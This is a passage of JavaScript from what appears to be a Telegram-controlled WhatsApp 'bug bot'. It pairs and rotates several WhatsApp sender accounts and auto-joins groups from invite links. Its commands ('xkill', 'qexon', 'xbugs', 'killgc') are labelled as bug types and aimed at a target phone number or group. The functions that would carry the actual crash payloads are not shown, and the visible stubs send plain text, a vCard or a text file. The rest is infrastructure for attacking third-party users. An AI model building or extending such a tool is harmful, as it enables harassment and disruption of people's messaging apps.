        }

        // Reconnect tepat 1x. Jika socket hasil retry ikut mati sebelum OPEN,
        // scheduleReconnect() melihat counter=1 lalu STOP dan tidak loop lagi.
        const queued = scheduleReconnect(fresh, `close-${code || 'unknown'}`)
        console.warn(
          `[WA SENDER] owner=${ownerId} phone=${phone} DISCONNECTED code=${code || 0} • ` +
          (queued ? 'RECONNECT=1X' : 'RECONNECT=STOP')
        )
        return
      }
    })

    if (state?.creds?.registered) {
      updateDevice(ownerId, phone, { paired: true })
    }

    return {
      ...runtimeRow,
      registered: Boolean(state?.creds?.registered)
    }
  })()

  rt.starts.set(key, job)
  try {
    return await job
  } finally {
    rt.starts.delete(key)
  }
}

async function resetLoggedOutSession(ownerId, phone) {
  const key = deviceKey(ownerId, phone)

  await closeSocket(key).catch(() => {})

  try {
    fs.rmSync(sessionDir(ownerId, phone), {
      recursive: true,
      force: true
    })
  } catch {}

  fs.mkdirSync(sessionDir(ownerId, phone), { recursive: true })

  updateDevice(ownerId, phone, {
    active: true,
    paired: false,
    status: 'reset_for_pairing',
    lastError: ''
  })
}

async function requestPairCode(ownerId, phone, notifyConnected) {
  const runtimeRow = await startDevice({ ownerId, phone }, {
    reason: 'pairing',
    notifyConnected,
    forceNew: true
  })

  if (runtimeRow?.registered) {
    return { alreadyPaired: true, code: '' }
  }

  await sleep(1200)

  let lastError = null
  const key = deviceKey(ownerId, phone)

  for (let attempt = 1; attempt <= PAIRING_RETRIES; attempt++) {
    try {
      // Ambil row terkini agar retry tidak memakai socket yang sudah diganti/ditutup.
      const currentRow = runtime().sockets.get(key)
      const pairingSock = currentRow?.sock || runtimeRow?.sock
      if (!pairingSock) throw new Error('PAIRING_SOCKET_TIDAK_TERSEDIA')

      let code = ''
      if (CUSTOM_PAIR_CODE.length === 8) {
        try {
          code = await pairingSock.requestPairingCode(phone, CUSTOM_PAIR_CODE)
        } catch {
          code = await pairingSock.requestPairingCode(phone)
        }
      } else {
        code = await pairingSock.requestPairingCode(phone)
      }

      if (code) {
        const activeRow = runtime().sockets.get(key) || runtimeRow

        updateDevice(ownerId, phone, {
          active: true,
          paired: false,
          status: 'pairing',
          pairingRequestedAt: new Date().toISOString()
        })

        // Jika kode tidak pernah dipakai, jangan biarkan websocket pairing
        // menggantung selamanya di RAM.
        schedulePairingTimeout(ownerId, phone, activeRow)

        return { alreadyPaired: false, code: String(code) }
      }
    } catch (error) {
      lastError = error
      await sleep(Math.min(3000, 700 * attempt))
    }
  }

  // Semua retry gagal: socket pairing wajib dibersihkan agar tidak jadi zombie.
  const currentRow = runtime().sockets.get(key)
  if (currentRow) {
    await closeSocket(key, {
      expectedRow: currentRow,
      reason: 'PAIRING_CODE_GAGAL'
    }).catch(() => {})
  }

  updateDevice(ownerId, phone, {
    active: false,
    status: 'pairing_failed',
    lastError: String(lastError?.message || 'PAIRING_CODE_GAGAL')
  })

  throw new Error(
    `PAIRING_CODE_GAGAL${lastError?.message ? `: ${lastError.message}` : ''}`
  )
}

async function bootstrapSavedSenders() {
  const rt = runtime()
  if (rt.bootstrapped) return
  rt.bootstrapped = true
  ensureDirs()

  const devices = Object.values(readStore().devices)
    .filter((row) => row?.active !== false)

  if (!devices.length) {
    console.log('[WA SENDER AUTO RECONNECT] tidak ada sender tersimpan')
    return
  }

  console.log(`[WA SENDER AUTO RECONNECT] mencoba ${devices.length} sender tersimpan`)

  for (const row of devices) {
    startDevice(row, { reason: 'startup-auto-reconnect' })
      .then(() => {
        console.log(
          `[WA SENDER AUTO RECONNECT] owner=${row.ownerId} phone=${row.phone} STARTED`
        )
      })
      .catch((error) => {
        console.warn(
          `[WA SENDER AUTO RECONNECT] owner=${row.ownerId} phone=${row.phone} FAIL: ` +
          String(error?.message || error)
        )
      })

    await sleep(Math.max(250, Number(process.env.WA_STARTUP_STAGGER_MS || 1000)))
  }
}

function ownerIdFrom(ctx = {}) {
  return Number(ctx?.self?.id || 0)
}

function maskPhone(phone = '') {
  const digits = String(phone || '').replace(/\D/g, '')
  if (!digits) return '-'
  if (digits.length <= 7) return digits
  return `${digits.slice(0, 3)}••••${digits.slice(-4)}`
}

function botApiErrorText(payload, status = 0) {
  return String(
    payload?.description ||
    payload?.error ||
    `BOT_API_HTTP_${status || 'UNKNOWN'}`
  ).trim()
}

async function fetchRichPhoto(url) {
  const response = await fetch(String(url), {
    method: 'GET',
    redirect: 'follow',
    cache: 'no-store',
    signal: AbortSignal.timeout(RICH_IMAGE_TIMEOUT_MS)
  })

  if (!response.ok) {
    throw new Error(`RICH_IMAGE_HTTP_${response.status}`)
  }

  const mime = String(
    response.headers.get('content-type') || 'image/jpeg'
  ).split(';')[0].trim()

  if (!mime.startsWith('image/')) {
    throw new Error('RICH_IMAGE_NOT_IMAGE')
  }

  const buffer = Buffer.from(await response.arrayBuffer())
  if (!buffer.length) throw new Error('RICH_IMAGE_EMPTY')

  return {
    buffer,
    mime,
    fileName: mime.includes('png') ? 'meyymell.png' : 'meyymell.jpg'
  }
}

async function uploadRichPhoto(ctx, imageUrl) {
  const manager = ctx?.manager
  const token = String(manager?.controlUI?.token || '').trim()
  const ownerId = Number(ctx?.self?.id || 0)

  if (!token || !ownerId) {
    throw new Error('RICH_GUEST_NOT_READY')
  }

  const media = await fetchRichPhoto(imageUrl)
  const form = new FormData()

  form.append('chat_id', String(ownerId))
  form.append('disable_notification', 'true')
  form.append(
    'photo',
    new Blob([media.buffer], { type: media.mime }),
    media.fileName
  )

  const response = await fetch(
    `https://api.telegram.org/bot${token}/sendPhoto`,
    {
      method: 'POST',
      body: form,
      signal: AbortSignal.timeout(RICH_IMAGE_TIMEOUT_MS)
    }
  )

  const payload = await response.json().catch(() => null)

  if (!response.ok || payload?.ok !== true) {
    throw new Error(botApiErrorText(payload, response.status))
  }

  const photos = Array.isArray(payload?.result?.photo)
    ? payload.result.photo
    : []

  const fileId = String(photos.at(-1)?.file_id || '').trim()
  if (!fileId) throw new Error('RICH_GUEST_FILE_ID_EMPTY')

  return {
    fileId,
    chatId: ownerId,
    messageId: Number(payload?.result?.message_id || 0)
  }
}

async function deleteTempRichPhoto(ctx, uploaded) {
  if (!ctx?.manager?.controlUI || !uploaded?.chatId || !uploaded?.messageId) {
    return
  }

  try {
    await ctx.manager.controlUI.call('deleteMessage', {
      chat_id: uploaded.chatId,
      message_id: uploaded.messageId
    })
  } catch {}
}

async function sendRichPhotoSafe(ctx, html, imageUrl, options = {}) {
  const manager = ctx?.manager
  const ownerId = Number(ctx?.self?.id || 0)

  if (
    manager &&
    ownerId &&
    typeof manager._sendGuestBridge === 'function' &&
    manager.controlBotSupportsGuest === true &&
    manager?.controlUI?.token &&
    (!manager._guestCanTry || manager._guestCanTry(ctx.msg, ownerId))
  ) {
    let uploaded = null
    let payloadKey = ''

    try {
      uploaded = await uploadRichPhoto(ctx, imageUrl)

      payloadKey = createRichPayload(
        ownerId,
        {
          html: String(html || ''),
          title: String(options.title || 'MEYYMELL'),
          description: String(options.description || 'WhatsApp Sender'),
          replyMarkup: options.replyMarkup,
          media: [
            {
              id: 'cover',
              media: {
                type: 'photo',
                media: uploaded.fileId
              }
            }
          ]
        },
        60_000
      )

      await manager._sendGuestBridge(
        ctx.client,
        ctx.msg,
        ownerId,
        `ubrichguest:${ownerId}:${payloadKey}`
      )

      return true
    } catch (error) {
      console.warn('[WA RICH PHOTO FALLBACK]', error?.message || error)
    } finally {
      if (payloadKey) deleteRichPayload(payloadKey)
      if (uploaded) await deleteTempRichPhoto(ctx, uploaded)
    }
  }

  return sendRichSafe(ctx, html, {
    ...options,
    thumbnailUrl: imageUrl
  })
}


function bugModeLabel(mode = '') {
  return String(FEATURE_LABELS?.[mode]?.mode || String(mode).toUpperCase() || 'UNKNOWN')
}

function bugTypeLabel(mode = '') {
  return String(FEATURE_LABELS?.[mode]?.type || 'UNKNOWN')
}

function senderOnlineLabel(count = 0) {
  const total = Number(count || 0)
  return `${total} SENDER ONLINE`
}

function senderFallbackLabel() {
  return 'AUTO SWITCH SENDER ONLINE • SENDER PUTUS RECONNECT MAKSIMAL 1X'
}

function currentSenderLabel(phone = '') {
  const masked = maskPhone(phone)
  return masked === '-' ? '-' : `${masked}`
}

function activeSenderRows(ownerId) {
  const id = Number(ownerId || 0)
  if (!id) return []

  return [...runtime().sockets.values()]
    .filter((row) =>
      Number(row?.ownerId) === id &&
      row?.state === 'open' &&
      row?.sock &&
      (row.sock.user || row.sock.ws?.readyState === 1)
    )
    .sort((a, b) => String(a.phone).localeCompare(String(b.phone)))
}

function rotatedActiveSenders(ownerId) {
  const rows = activeSenderRows(ownerId)
  if (!rows.length) return []

  const rt = runtime()
  const key = String(Number(ownerId))
  const start = Math.max(0, Number(rt.roundRobinCursor.get(key) || 0)) % rows.length
  rt.roundRobinCursor.set(key, (start + 1) % rows.length)

  return [
    ...rows.slice(start),
    ...rows.slice(0, start)
  ]
}

async function sendViaSock(sock, target, content) {
  if (!sock) {
    const error = new Error('SENDER_SOCKET_TIDAK_TERSEDIA')
    error.code = 'NO_SOCK'
    throw error
  }

  if (!target) {
    const error = new Error('TARGET_TIDAK_VALID')
    error.code = 'INVALID_TARGET'
    throw error
  }

  const socketOpen = Boolean(sock.user || sock.ws?.readyState === 1)
  if (!socketOpen) {
    const error = new Error('SENDER_SOCKET_OFFLINE')
    error.code = 'SOCK_OFFLINE'
    throw error
  }

  return Promise.race([
    sock.sendMessage(target, content),
    new Promise((_, reject) => {
      const timer = setTimeout(() => reject(new Error('SEND_TIMEOUT')), 20_000)
      timer.unref?.()
    })
  ])
}

async function runWithActiveSock(ownerId, target, processFn) {
  const candidates = rotatedActiveSenders(ownerId)

  if (!candidates.length) {
    const error = new Error('TIDAK_ADA_SENDER_ONLINE')
    error.code = 'NO_ACTIVE_SENDER'
    throw error
  }

  let lastError = null

  for (const row of candidates) {
    const sock = row?.sock

    try {
      const result = await processFn(sock, target)

      return {
        ...(result && typeof result === 'object' ? result : {}),
        senderPhone: String(row.phone),
        senderOwnerId: Number(row.ownerId)
      }
    } catch (error) {
      lastError = error
      console.warn(
        `[WA PROCESS FAIL] owner=${ownerId} sender=${row?.phone || '-'}: ` +
        String(error?.message || error)
      )
    }
  }

  const error = new Error(
    `SEMUA_SENDER_GAGAL${lastError?.message ? `: ${lastError.message}` : ''}`
  )
  error.code = 'ALL_SENDERS_FAILED'
  error.cause = lastError
  throw error
}

function targetFromArgs(rawArgs = '') {
  const phone = normalizePhone(rawArgs)
  if (!phone) return null

  return {
    phone,
    jid: `${phone}@s.whatsapp.net`
  }
}

function activeSenderStatusHtml(ctx, ownerId) {
  const rows = activeSenderRows(ownerId)

  if (!rows.length) {
    return `
<h1>${pe(ctx, 'offline')} SENDER TIDAK TERSEDIA</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✕ OFFLINE</b></td></tr>
<tr><th>${pe(ctx, 'pair')} Solusi</th><td>Gunakan <code>${esc(ctx.prefix)}addsender 628xxxxxxxxxx</code></td></tr>
</table>
<footer>${pe(ctx, 'retry')} Session valid tetap dicoba reconnect otomatis.</footer>`.trim()
  }

  return `
<h1>${pe(ctx, 'online')} SENDER SIAP</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Online</th><td><b>${rows.length} SENDER</b></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✓ ONLINE</b></td></tr>
</table>`.trim()
}


// ============================================================
// FIX JOIN GROUP MENGGUNAKAN LOGIKA PERSIS DARI USERBOT (ANTI CRASH)
// ============================================================
async function joinGroupWithSock(sock, inviteCode) {
  if (!sock) {
    const error = new Error('SOCK_TIDAK_DITEMUKAN')
    error.code = 'NO_SOCK'
    throw error
  }

  let groupJid = '';

  try {
    groupJid = await sock.groupAcceptInvite(inviteCode);
  } catch (e) {
    const err = String(e?.message || "").toLowerCase();

    if (
      err.includes("forbidden") ||
      err.includes("401") ||
      err.includes("403") ||
      err.includes("not-authorized")
    ) {
      const denied = new Error('Gagal masuk grup!\n\nPenyebab:\nGrup PRIVATE / perlu approval admin.');
      denied.code = 'GROUP_JOIN_DENIED';
      throw denied;
    }

    if (
      err.includes("already") ||
      err.includes("member") ||
      err.includes("exists") ||
      err.includes("409")
    ) {
      try {
        const inviteInfo = await sock.groupGetInviteInfo(inviteCode);

        if (!inviteInfo || !inviteInfo.id) {
          const errExp = new Error('Link expired / tidak valid.');
          errExp.code = 'GROUP_LINK_EXPIRED';
          throw errExp;
        }

        groupJid = inviteInfo.id;
      } catch (getInfoErr) {
        const getErr = new Error(`Gagal ambil info grup.`);
        getErr.code = 'GROUP_INFO_FAILED';
        throw getErr;
      }
    } else {
      const unknownErr = new Error(`Gagal join grup: ${e?.message || "Unknown error"}`);
      unknownErr.code = 'GROUP_JOIN_FAILED';
      throw unknownErr;
    }
  }

  if (!groupJid || !String(groupJid).includes("@g.us")) {
    const error = new Error('groupJid tidak valid.');
    error.code = 'GROUP_JID_INVALID';
    throw error;
  }

  return String(groupJid);
}


async function hiyuuu(sock, target) {
  return sendViaSock(sock, target, {
    text: 'XBugs • sender aktif'
  })
}

async function sendXkill(sock, target) {
  const phone = String(target || '').split('@')[0].replace(/\D/g, '') || '0'
  return sendViaSock(sock, target, {
    contacts: {
      displayName: 'XKill',
      contacts: [
        {
          vcard: [
            'BEGIN:VCARD',
            'VERSION:3.0',
            'FN:XKill',
            `TEL;type=CELL;type=VOICE;waid=${phone}:+${phone}`,
            'END:VCARD'
          ].join('\\n')
        }
      ]
    }
  })
}

async function sendQexon(sock, target) {
  const body = [
    'Qexon',
    'Sender aktif',
    `Time: ${new Date().toISOString()}`
  ].join('\\n')

  return sendViaSock(sock, target, {
    document: Buffer.from(body, 'utf8'),
    mimetype: 'text/plain',
    fileName: 'qexon.txt',
    caption: 'Qexon • sender aktif'
  })
}

function parseGroupInviteLink(value = '') {
  const raw = String(value || '').trim()

  const match = raw.match(
    /^https:\/\/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)(?:\?.*)?$/i
  )

  if (!match?.[1]) return null

  return {
    link: raw,
    code: match[1]
  }
}

function shortGroupLink(link = '') {
  const parsed = parseGroupInviteLink(link)
  if (!parsed) return '-'

  const code = parsed.code
  const masked = code.length > 10
    ? `${code.slice(0, 5)}••••${code.slice(-4)}`
    : code

  return `chat.whatsapp.com/${masked}`
}


async function sendKillgc(sock, target) {
  return sendViaSock(sock, target, {
    text: 'KillGC • sender aktif'
  })
}

async function runOneGroupSender(ownerId, inviteLink) {
  const candidates = rotatedActiveSenders(ownerId)

  if (!candidates.length) {
    const error = new Error('TIDAK_ADA_SENDER_ONLINE')
    error.code = 'NO_ACTIVE_SENDER'
    throw error
  }

  let lastError = null

  for (const row of candidates) {
    try {
      const groupJid = await killgcRequest(
        row.sock,
        inviteLink
      )

      return groupJid
    } catch (error) {
      lastError = error
      console.warn(
        `[WA KILLGC] sender fallback: ${String(error?.message || error)}`
      )
    }
  }

  const error = new Error(
    `${lastError?.message ? lastError.message : 'SEMUA_SENDER_GROUP_GAGAL'}`
  )

  error.code = lastError?.code || 'GROUP_ALL_SENDERS_FAILED'
  throw error
}

function groupProcessHtml(ctx, inviteLink, onlineCount) {
  return `
<h1>${pe(ctx, 'process')} KILLGC • PROSES</h1>
<p>${pe(ctx, 'wait')} Sender join otomatis ke grup, setelah berhasil langsung send.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><code>${esc(shortGroupLink(inviteLink))}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel('killgc'))}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Mode</th><td><b>${esc(bugModeLabel('killgc'))}</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Sender</th><td><b>${esc(senderOnlineLabel(onlineCount))}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Switch</th><td><b>${esc(senderFallbackLabel())}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Alur</th><td><b>SENDER JOIN OTOMATIS → SEND</b></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>SEDANG DIPROSES</b></td></tr>
</table>
<footer>${pe(ctx, 'gift')} MEYYMELL • GROUP SENDER</footer>`.trim()
}

async function runGroupFeature(ctx) {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return

  const parsed = parseGroupInviteLink(ctx.rawArgs || '')
  const onlineCount = activeSenderRows(ownerId).length

  if (!parsed) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'title')} KILLGC</h1>
<p>${pe(ctx, 'info')} Masukkan link undangan grup WhatsApp.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Format</th><td><code>${esc(ctx.prefix)}killgc https://chat.whatsapp.com/xxxx</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel('killgc'))}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Mode</th><td><b>${esc(bugModeLabel('killgc'))}</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Sender</th><td><b>${esc(senderOnlineLabel(onlineCount))}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Switch</th><td><b>${esc(senderFallbackLabel())}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Alur</th><td><b>SENDER JOIN OTOMATIS → SEND</b></td></tr>
</table>`, {
      title: 'KillGC',
      description: 'Satu sender online dipilih otomatis, join grup otomatis, lalu send.'
    })
  }

  if (!onlineCount) {
    return sendRichSafe(
      ctx,
      activeSenderStatusHtml(ctx, ownerId),
      {
        title: 'WhatsApp Sender Offline',
        description: 'Tidak ada sender WhatsApp online.'
      }
    )
  }

  await sendRichPhotoSafe(
    ctx,
    groupProcessHtml(
      ctx,
      parsed.link,
      onlineCount
    ),
    PROCESS_IMAGE_URL,
    {
      title: 'KillGC • Proses',
      description: 'Sender join otomatis lalu send.'
    }
  )

  try {
    const result = await runOneGroupSender(
      ownerId,
      parsed.link
    )

    console.log(
      `[WA KILLGC DONE] group=${result} status=SUCCESS`
    )

    return sendRichPhotoSafe(
      ctx,
      `
<h1>${pe(ctx, 'success')} KILLGC • SELESAI</h1>
<p>${pe(ctx, 'status')} Sender berhasil join otomatis / sudah menjadi member, lalu send selesai.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><code>${esc(shortGroupLink(parsed.link))}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel('killgc'))}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Mode</th><td><b>${esc(bugModeLabel('killgc'))}</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Sender</th><td><b>${esc(senderOnlineLabel(onlineCount))}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Switch</th><td><b>${esc(senderFallbackLabel())}</b></td></tr>
<tr><th>${pe(ctx, 'online')} Status</th><td><b>✓ SUCCESS</b></td></tr>
</table>
<footer>${pe(ctx, 'gift')} MEYYMELL • GROUP SELESAI</footer>`,
      DONE_IMAGE_URL,
      {
        title: 'KillGC • Success',
        description: 'Join/member group dan pengiriman selesai.'
      }
    )
  } catch (error) {
    const note = String(error?.message || error)

    console.warn(
      `[WA KILLGC DONE] status=FAIL error=${note}`
    )

    return sendRichPhotoSafe(
      ctx,
      `
<h1>${pe(ctx, 'offline')} KILLGC • GAGAL</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><code>${esc(shortGroupLink(parsed.link))}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel('killgc'))}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Mode</th><td><b>${esc(bugModeLabel('killgc'))}</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Sender</th><td><b>${esc(senderOnlineLabel(onlineCount))}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Switch</th><td><b>${esc(senderFallbackLabel())}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✕ TIDAK SELESAI</b></td></tr>
</table>
<details open>
<summary>${pe(ctx, 'info')} KETERANGAN</summary>
<p>${esc(note)}</p>
</details>`,
      DONE_IMAGE_URL,
      {
        title: 'KillGC • Gagal',
        description: note
      }
    )
  }
}

function normalProcessHtml(ctx, mode, target, onlineCount) {
  return `
<h1>${pe(ctx, 'process')} ${String(mode).toUpperCase()} • PROSES</h1>
<p>${pe(ctx, 'wait')} Request diterima dan proses sedang berjalan.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Target</th><td><code>${esc(target.phone)}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Mode</th><td><b>${esc(bugModeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Sender</th><td><b>${esc(senderOnlineLabel(onlineCount))}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Switch</th><td><b>${esc(senderFallbackLabel())}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>SEDANG DIPROSES</b></td></tr>
</table>
<footer>${pe(ctx, 'gift')} MEYYMELL • MULTI SENDER</footer>`.trim()
}

async function runSenderFeature(ctx, mode = 'xbugs') {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return

  const target = targetFromArgs(ctx.rawArgs || '')
  const onlineCount = activeSenderRows(ownerId).length

  if (!target) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'title')} ${String(mode).toUpperCase()}</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Format</th><td><code>${esc(ctx.prefix)}${esc(mode)} 628xxxxxxxxxx</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Mode</th><td><b>${esc(bugModeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Sender</th><td><b>${esc(senderOnlineLabel(onlineCount))}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Switch</th><td><b>${esc(senderFallbackLabel())}</b></td></tr>
</table>`, {
      title: String(mode).toUpperCase(),
      description: 'Masukkan nomor WhatsApp tujuan.'
    })
  }

  if (!onlineCount) {
    return sendRichSafe(ctx, activeSenderStatusHtml(ctx, ownerId), {
      title: 'WhatsApp Sender Offline',
      description: 'Tidak ada sender WhatsApp yang sedang online.'
    })
  }

  await sendRichPhotoSafe(
    ctx,
    normalProcessHtml(ctx, mode, target, onlineCount),
    PROCESS_IMAGE_URL,
    {
      title: `${String(mode).toUpperCase()} • Proses`,
      description: 'Request sedang diproses.'
    }
  )

  try {
    const processFn =
      mode === 'xkill' ? xkillRequest :
      mode === 'qexon' ? qexonRequest :
      raraaimupp

    const result = await runWithActiveSock(
      ownerId,
      target.jid,
      processFn
    )

    const latestOnlineCount = activeSenderRows(ownerId).length

    console.log(
      `[WA ${String(mode).toUpperCase()} DONE] ` +
      `target=${target.phone} status=SUCCESS`
    )

    return sendRichPhotoSafe(
      ctx,
      `
<h1>${pe(ctx, 'success')} ${String(mode).toUpperCase()} • SELESAI</h1>
<p>${pe(ctx, 'status')} Proses selesai dengan baik.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Target</th><td><code>${esc(target.phone)}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Mode</th><td><b>${esc(bugModeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'info')} Type</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Sender</th><td><b>${esc(senderOnlineLabel(latestOnlineCount))}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Switch</th><td><b>${esc(senderFallbackLabel())}</b></td></tr>
<tr><th>${pe(ctx, 'device')} Sender Dipakai</th><td><code>${esc(currentSenderLabel(result?.senderPhone || ''))}</code></td></tr>
<tr><th>${pe(ctx, 'online')} Status</th><td><b>✓ SUCCESS</b></td></tr>
</table>
<footer>${pe(ctx, 'gift')} MEYYMELL • REQUEST SELESAI</footer>`,
      DONE_IMAGE_URL,
      {
        title: `${String(mode).toUpperCase()} • Success`,
        description: 'Proses selesai.'
      }
    )
  } catch (error) {
    const latestOnlineCount = activeSenderRows(ownerId).length

    console.warn(
      `[WA ${String(mode).toUpperCase()} DONE] ` +
      `target=${target.phone} status=FAIL error=${String(error?.message || error)}`
    )

    return sendRichPhotoSafe(
      ctx,
      `
<h1>${pe(ctx, 'offline')} ${String(mode).toUpperCase()} • GAGAL</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Target</th><td><code>${esc(target.phone)}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Mode</th><td><b>${esc(bugModeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'info')} Type</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Sender</th><td><b>${esc(senderOnlineLabel(latestOnlineCount))}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Switch</th><td><b>${esc(senderFallbackLabel())}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✕ GAGAL</b></td></tr>
</table>
<details open>
<summary>${pe(ctx, 'info')} KETERANGAN</summary>
<p>${esc(error?.message || error)}</p>
</details>`,
      DONE_IMAGE_URL,
      {
        title: `${String(mode).toUpperCase()} • Gagal`,
        description: 'Proses belum berhasil.'
      }
    )
  }
}

async function xbugs(ctx) {
  return runSenderFeature(ctx, 'xbugs')
}

async function xkill(ctx) {
  return runSenderFeature(ctx, 'xkill')
}

async function qexon(ctx) {
  return runSenderFeature(ctx, 'qexon')
}

async function killgc(ctx) {
  return runGroupFeature(ctx)
}


async function accessDenied(ctx) {
  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} AKSES WASENDER DITOLAK</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✕ TIDAK PUNYA AKSES</b></td></tr>
<tr><th>${pe(ctx, 'info')} Info</th><td>Minta owner menambahkan kamu lewat <code>${esc(ctx.prefix)}addakses</code> atau daftarkan group ini lewat <code>${esc(ctx.prefix)}addgroup</code>.</td></tr>
</table>`)
}

async function ownerOnlyIgnored(ctx, fn) {
  if (!isOwnerRequester(ctx)) return
  return fn(ctx)
}

async function accessAllowed(ctx, fn) {
  if (!hasWaAccess(ctx)) return accessDenied(ctx)
  return fn(ctx)
}

async function addAccess(ctx) {
  if (!isOwnerRequester(ctx)) return

  const ownerId = ownerIdFrom(ctx)
  const target = await resolveReplyAccessTarget(ctx)

  if (!target?.id) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'pair')} ADD AKSES WASENDER</h1>
<p>${pe(ctx, 'info')} Command ini wajib dipakai dengan reply pesan user yang mau diberi akses.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Cara</th><td><b>Reply pesan user → ${esc(ctx.prefix)}addakses</b></td></tr>
<tr><th>${pe(ctx, 'status')} Target</th><td><b>OTOMATIS DARI USER YANG DIREPLY</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Dibatasi</th><td><b>ADDSENDER & DELSENDER</b></td></tr>
</table>`)
  }

  if (Number(target.id) === Number(ownerId)) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'online')} OWNER SUDAH PUNYA AKSES</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>OWNER FULL ACCESS</b></td></tr>
</table>`)
  }

  const saved = saveWaAccess(ownerId, target)
  const display = saved.username ? `@${saved.username}` : (saved.firstName || `ID ${saved.id}`)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'success')} AKSES DITAMBAHKAN</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} User</th><td><b>${esc(display)}</b></td></tr>
<tr><th>${pe(ctx, 'info')} ID</th><td><code>${esc(saved.id)}</code></td></tr>
<tr><th>${pe(ctx, 'online')} Akses</th><td><b>SEMUA FITUR WASENDER</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Dibatasi</th><td><b>ADDSENDER & DELSENDER</b></td></tr>
</table>
<footer>${pe(ctx, 'gift')} Akses tersimpan permanen di data/wa-sender/access.json</footer>`)
}

async function delAccess(ctx) {
  if (!isOwnerRequester(ctx)) return

  const ownerId = ownerIdFrom(ctx)
  const target = await resolveAccessTarget(ctx)

  if (!target?.id) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} DEL AKSES WASENDER</h1>
<p>${pe(ctx, 'info')} Reply pesan user atau masukkan @username / ID Telegram.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Reply</th><td><b>Reply pesan user → ${esc(ctx.prefix)}delakses</b></td></tr>
<tr><th>${pe(ctx, 'target')} Username</th><td><code>${esc(ctx.prefix)}delakses @username</code></td></tr>
<tr><th>${pe(ctx, 'target')} ID</th><td><code>${esc(ctx.prefix)}delakses 123456789</code></td></tr>
</table>`)
  }

  const removed = deleteWaAccess(ownerId, target.id)
  const display = target.username ? `@${target.username.replace(/^@/, '')}` : (target.firstName || `ID ${target.id}`)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, removed ? 'success' : 'offline')} ${removed ? 'AKSES DIHAPUS' : 'AKSES TIDAK DITEMUKAN'}</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} User</th><td><b>${esc(display)}</b></td></tr>
